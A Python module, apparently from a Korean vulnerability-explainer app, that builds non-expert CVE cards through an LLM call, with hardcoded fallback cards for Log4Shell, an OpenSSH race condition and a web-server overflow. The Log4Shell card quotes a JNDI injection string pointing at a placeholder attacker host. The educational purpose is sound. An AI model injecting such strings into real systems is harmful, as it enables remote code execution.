"""
AI-FR03-01: CVE 카드 생성 서비스 (한국어 요약 + 비유 + 단계 설명)
LLM을 호출하여 비전문가도 이해할 수 있는 설명을 생성한다.
"""
import json
import httpx
from typing import List, Optional
from app.core.config import LLM_API_KEY, LLM_API_URL, LLM_MODEL, FALLBACK_CVE_IDS
from app.core.logger import get_logger
from app.schemas.cve_card import CveCardResponse, AttackStage
from app.services.nvd_fetcher import fetch_cve_detail
from app.services.epss_fetcher import fetch_epss
from app.services.kev_fetcher import fetch_kev_set

logger = get_logger(__name__)

# 오프라인 폴백 카드 (데모 보장용, FR-03 비기능 요건)
FALLBACK_CARDS = {
    "CVE-2021-44228": CveCardResponse(
        cve_id="CVE-2021-44228",
        summary_ko="Apache Log4j 라이브러리의 로그 처리 과정에서 외부 서버로 연결을 유도하는 특수 문자열을 삽입해 원격 코드를 실행할 수 있습니다.",
        analogy_ko="마치 편지에 '이 주소로 연락하세요'라는 메모를 숨겨 놓으면, 편지를 받은 사람이 나도 모르게 해커의 서버에 연결되는 것과 같습니다.",
        stages=[
            AttackStage(step=1, title="공격자 준비", description="악성 LDAP 서버와 페이로드 준비", is_vulnerable=False),
            AttackStage(step=2, title="페이로드 삽입", description="${jndi:ldap://attacker.com/a} 형태의 문자열을 로그에 기록되는 입력값에 삽입", is_vulnerable=True),
            AttackStage(step=3, title="Log4j 처리", description="Log4j가 JNDI 조회를 수행하며 공격자 서버에 연결", is_vulnerable=True),
            AttackStage(step=4, title="원격 코드 실행", description="공격자 서버에서 악성 Java 클래스 로드 및 서버에서 실행", is_vulnerable=True),
            AttackStage(step=5, title="시스템 장악", description="공격자가 서버 내에서 명령 실행 가능 상태", is_vulnerable=False),
        ],
        cvss=10.0,
        epss=0.97,
        kev=True,
        published_date=None,
        nvd_url="https://nvd.nist.gov/vuln/detail/CVE-2021-44228",
        ai_generated=False,
    ),
    "CVE-2024-6387": CveCardResponse(
        cve_id="CVE-2024-6387",
        summary_ko="OpenSSH 서버에서 로그인 시간 초과 처리 중 경쟁 조건이 발생해 인증 없이 원격 코드 실행이 가능합니다.",
        analogy_ko="은행 창구에 여러 번 동시에 접근해 직원이 혼란한 틈을 타 금고를 여는 것과 같습니다.",
        stages=[
            AttackStage(step=1, title="연결 시도", description="공격자가 SSH 서버에 대량 연결을 맺음", is_vulnerable=False),
            AttackStage(step=2, title="타임아웃 유도", description="LoginGraceTime 내에 인증을 완료하지 않아 타임아웃 신호 발생", is_vulnerable=True),
            AttackStage(step=3, title="경쟁 조건 발생", description="SIGALRM 핸들러와 메인 스레드가 동시에 같은 메모리 영역 접근", is_vulnerable=True),
            AttackStage(step=4, title="힙 손상", description="타이밍 조작으로 힙 메모리 구조 변조 성공", is_vulnerable=True),
            AttackStage(step=5, title="원격 코드 실행", description="손상된 메모리를 통해 root 권한으로 명령 실행", is_vulnerable=False),
        ],
        cvss=8.1,
        epss=0.08,
        kev=False,
        published_date=None,
        nvd_url="https://nvd.nist.gov/vuln/detail/CVE-2024-6387",
        ai_generated=False,
    ),
    "CVE-2026-142748": CveCardResponse(
        cve_id="CVE-2026-142748",
        summary_ko="NemesIIS 웹 서버의 HTTP 요청 처리 중 버퍼 오버플로우가 발생해 원격에서 임의 코드를 실행할 수 있습니다.",
        analogy_ko="식당 주문서에 허용량보다 긴 메뉴 이름을 적으면, 주방 컴퓨터가 오작동해 해커가 주방을 직접 제어하는 것과 같습니다.",
        stages=[
            AttackStage(step=1, title="취약 엔드포인트 탐색", description="공격자가 IIS 서버의 처리 한계를 테스트", is_vulnerable=False),
            AttackStage(step=2, title="악성 HTTP 요청 전송", description="과도하게 긴 헤더를 포함한 HTTP 요청을 전송", is_vulnerable=True),
            AttackStage(step=3, title="버퍼 오버플로우", description="스택 메모리가 덮어쓰여 반환 주소 변조", is_vulnerable=True),
            AttackStage(step=4, title="셸코드 실행", description="공격자가 준비한 코드가 IIS 프로세스 권한으로 실행", is_vulnerable=False),
            AttackStage(step=5, title="시스템 제어", description="웹 서버 프로세스 완전 장악", is_vulnerable=False),
        ],
        cvss=9.8,
        epss=0.45,
        kev=False,
        published_date=None,
        nvd_url="https://nvd.nist.gov/vuln/detail/CVE-2026-142748",
        ai_generated=False,
    ),
}

_SYSTEM_PROMPT = """당신은 사이버 보안 전문가이자 교육자입니다.
CVE 취약점을 비전문가(금융권 인프라 담당자)도 이해할 수 있도록 한국어로 설명합니다.
반드시 JSON 형식으로만 응답하세요."""

_USER_PROMPT_TEMPLATE = """다음 CVE에 대해 아래 JSON 형식으로 응답하세요:

CVE ID: {cve_id}
영문 설명: {summary_en}

응답 형식:
{{
  "summary_ko": "한국어 요약 (3문장 이내)",
  "analogy_ko": "일상적인 비유로 설명 (2문장 이내)",
  "stages": [
    {{"step": 1, "title": "단계 제목", "description": "단계 설명", "is_vulnerable": false}},
    {{"step": 2, "title": "단계 제목", "description": "단계 설명", "is_vulnerable": true}},
    ...
  ]
}}

stages는 공격 단계를 3~6개로 나누어 표현하세요. is_vulnerable이 true인 단계가 실제 취약 지점입니다."""


async def generate_card(cve_id: str) -> CveCardResponse:
    """CVE 카드를 생성한다. 폴백 데이터 우선, 없으면 LLM 호출."""
    # 1. 오프라인 폴백 확인
    if cve_id in FALLBACK_CARDS:
        card = FALLBACK_CARDS[cve_id]
        # EPSS/KEV는 실시간으로 보강 시도
        try:
            epss_map = await fetch_epss([cve_id])
            kev_set = await fetch_kev_set()
            card.epss = epss_map.get(cve_id, card.epss)
            card.kev = cve_id in kev_set
        except Exception:
            pass
        return card

    # 2. NVD에서 원본 데이터 수집
    nvd_data = await fetch_cve_detail(cve_id)
    if not nvd_data:
        raise ValueError(f"{cve_id} 를 NVD에서 찾을 수 없습니다.")

    # 3. EPSS, KEV 병렬 조회
    epss_map = await fetch_epss([cve_id])
    kev_set = await fetch_kev_set()

    # 4. LLM 호출로 한국어 카드 생성
    stages, summary_ko, analogy_ko = await _call_llm(
        cve_id=cve_id,
        summary_en=nvd_data.get("summary_en", ""),
    )

    from datetime import date
    pub_str = nvd_data.get("published_date", "")
    pub_date = None
    if pub_str:
        try:
            pub_date = date.fromisoformat(pub_str)
        except ValueError:
            pass

    ai_generated = stages is not None and len(stages) > 0
    return CveCardResponse(
        cve_id=cve_id,
        summary_ko=summary_ko,
        analogy_ko=analogy_ko,
        stages=stages or [],
        cvss=nvd_data.get("cvss"),
        epss=epss_map.get(cve_id, 0.0),
        kev=cve_id in kev_set,
        published_date=pub_date,
        nvd_url=nvd_data.get("nvd_url", f"https://nvd.nist.gov/vuln/detail/{cve_id}"),
        ai_generated=ai_generated,
    )


async def _call_llm(cve_id: str, summary_en: str):
    """LLM API를 호출해 한국어 카드 내용을 생성한다."""
    if not LLM_API_URL or not LLM_API_KEY:
        logger.warning("LLM 설정 없음 — 빈 카드 반환")
        return [], None, None

    prompt = _USER_PROMPT_TEMPLATE.format(cve_id=cve_id, summary_en=summary_en)
    payload = {
        "model": LLM_MODEL,
        "messages": [
            {"role": "system", "content": _SYSTEM_PROMPT},
            {"role": "user", "content": prompt},
        ],
        "temperature": 0.3,
        "max_tokens": 1000,
    }
    headers = {"Authorization": f"Bearer {LLM_API_KEY}", "Content-Type": "application/json"}
    try:
        async with httpx.AsyncClient(timeout=30) as client:
            resp = await client.post(LLM_API_URL, json=payload, headers=headers)
            resp.raise_for_status()
            content = resp.json()["choices"][0]["message"]["content"]
            parsed = json.loads(content)
            stages = [AttackStage(**s) for s in parsed.get("stages", [])]
            return stages, parsed.get("summary_ko", ""), parsed.get("analogy_ko", "")
    except Exception as e:
        logger.warning(f"LLM 호출 실패: {e}")
        return [], None, None
